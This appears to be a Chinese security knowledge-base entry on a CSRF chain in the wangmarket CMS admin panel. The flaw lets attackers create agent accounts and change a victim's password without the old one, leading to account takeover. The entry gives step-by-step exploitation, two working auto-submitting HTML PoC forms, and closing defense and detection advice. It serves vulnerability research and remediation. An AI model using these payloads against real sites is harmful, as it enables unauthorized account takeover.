---
id: web-generic-csrf-wangmarket-agency-create-password-change
title: wangmarket 后台 CSRF 链：/agency/addAgencySave.do 创建代理账号 + /sites/updatePassword.do 改密不校验旧密码，诱导管理员访问即接管账号
type: scenario
domain: web
path: web/generic/csrf
technique: wangmarket-agency-create-password-change-csrf
tags:
- java
- wangmarket
- cms
- csrf
- account-takeover
- admin
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1088
  verified_at: '2026-12-12T21:07:16+08:00'
  notes: 已对照原文与31图核对：/agency/addAgencySave.do 抓包字段与自动提交页面、{"result":1,"info":"成功"} 响应、下级代理列表出现 caigo88 一致；/sites/updatePassword.do 仅 newPassword、无旧密码校验，CSRF 改密为 caigo888 后 agency/admin123 登录失败、caigo888 登录成功均有截图；inviteid 需要上级代理 ID 的边界已写明。
url: /docs/web/generic/csrf/web-generic-csrf-wangmarket-agency-create-password-change/
draft: false
kb_aliases:
- wangmarket CSRF
- 网市场 添加代理 CSRF
- updatePassword 无旧密码校验
- 后台改密 CSRF 接管
---

## 一句话结论

wangmarket（网市场云建站系统）后台多个接口没有 CSRF token：`/agency/addAgencySave.do` 可直接创建带攻击者指定用户名/密码的下级代理账号，`/sites/updatePassword.do` 修改密码只收 `newPassword`、既不校验旧密码也无 CSRF 防护；把自动提交表单的页面放到攻击者站点，诱导已登录的管理员/代理访问，即可新增归攻击者所有的代理账号或把受害者会话的密码改成攻击者值，随后用该账号登录接管权限（原文以 agency 账号改密后成功登录验证）。

## 原理

- **CSRF 成立的两个条件同时满足**：会话凭据随浏览器自动携带（Cookie 鉴权），且接口只校验会话、不校验请求来源/一次性 token；这两个接口都没有 CSRF token、也没有校验 `Referer`/`Origin`（原文抓包为普通 `application/x-www-form-urlencoded` POST）。
- **添加代理**：`POST /agency/addAgencySave.do` 的表单字段（`inviteid`、`contactUsername`、`phone`、`qq`、`companyName`、`address`、`email`、`username`、`password`）全部可由攻击者预先填好；管理员会话触发后返回 `{"result":1,"info":"成功"}`，系统中出现新的下级代理账号，攻击者用自己设置的账号密码登录。
- **修改密码**：`POST /sites/updatePassword.do` 只需 `newPassword`，不要求旧密码、无 token；受害者（登录态的代理用户）浏览器触发后，其账号密码被改为攻击者指定值，原文随后的登录验证确认用新密码可接管该账号。
- **放大面**：系统分总管理/代理/建站用户多角色，且原文提到大量功能点均缺 CSRF 防护，可与后台存储型 XSS 组合；管理员浏览攻击页面即完成敏感操作，无需交互。

## 触发条件

- 目标为 wangmarket（原文 v4.10）。
- 受害者已登录后台/代理门户，且浏览器访问攻击者页面（会话 Cookie 未限制 SameSite=Lax/Strict 时跨站 POST 生效）。
- 接口无 CSRF token 与来源校验（原文实测如此）。
- 攻击者知道受害者账号的用户名（改密接管需要；创建代理则不需要）。

## 利用步骤

1. 抓包确认目标接口：`/agency/addAgencySave.do`（新增代理）或 `/sites/updatePassword.do`（改密），确认无 CSRF token、无 Referer/Origin 校验。
2. 生成自动提交表单的 HTML，把参数预填为攻击者控制值（新代理的 username/password，或新的密码）。
3. 把页面托管在攻击者站点并诱导已登录受害者访问（或结合 XSS/水坑投放）。
4. 创建代理场景：提交后系统新增代理账号，攻击者用预设口令登录；改密场景：受害者会话密码被修改，攻击者用新密码登录其账号。
5. 用新账号继续访问后台功能（原文证据：改密后以 agency 账号 + 新口令登录成功）。

## PoC

```html
<!-- 改密 CSRF：受害者访问即把当前会话密码改为 caigo888 -->
<form action="http://target/sites/updatePassword.do" method="POST" id="f">
  <input type="hidden" name="newPassword" value="caigo888"/>
</form>
<script>document.getElementById('f').submit();</script>
```

```html
<!-- 创建代理 CSRF：以管理员会话新增攻击者控制的代理账号 -->
<form action="http://target/agency/addAgencySave.do" method="POST" id="g">
  <input type="hidden" name="inviteid" value="393"/>
  <input type="hidden" name="contactUsername" value="attacker"/>
  <input type="hidden" name="phone" value="13900000000"/>
  <input type="hidden" name="qq" value="10000"/>
  <input type="hidden" name="companyName" value="x"/>
  <input type="hidden" name="address" value="x"/>
  <input type="hidden" name="email" value="a@b.c"/>
  <input type="hidden" name="username" value="attacker"/>
  <input type="hidden" name="password" value="Passw0rd!"/>
</form>
<script>document.getElementById('g').submit();</script>
```

原文用 `history.pushState` 隐藏地址栏并把自动提交页面放在服务器上模拟触发，两处均返回 `{"result":1,"info":"成功"}`。

## 变体与关联

- 变体：系统其它后台功能点普遍缺 CSRF 防护（原文措辞"还有很多功能点存在csrf"），可按同一方法枚举"只认会话"的写接口；与后台存储型 XSS 组合可自动触发。
- 关联：后台 XSS 见 [[web-generic-xss-wangmarket-role-description-template-stored]]；SQL 注入见 [[web-generic-sqli-wangmarket-datadictionary-tablename]]。
- 边界：受害者 Cookie 若设置 `SameSite=Strict/Lax`，跨站 POST 不携带会话则失效；接口新增 token/Origin 校验后不成立；创建代理需要攻击者知道上级代理的 inviteid（可从页面/枚举获得）。

## 检测与防御

- 修复：所有写操作加 CSRF token 并在服务端校验；改密必须校验旧密码；校验 `Origin`/`Referer`；会话 Cookie 设置 `SameSite=Lax/Strict`、`HttpOnly`。
- 检测：`/agency/addAgencySave.do`、`/sites/updatePassword.do` 的跨站来源请求与短时间新账号创建；改密接口缺少旧密码字段的请求。
- 加固：敏感操作二次确认/验证码；后台仅限可信网络；审计"无 token 的表单接口"清单。
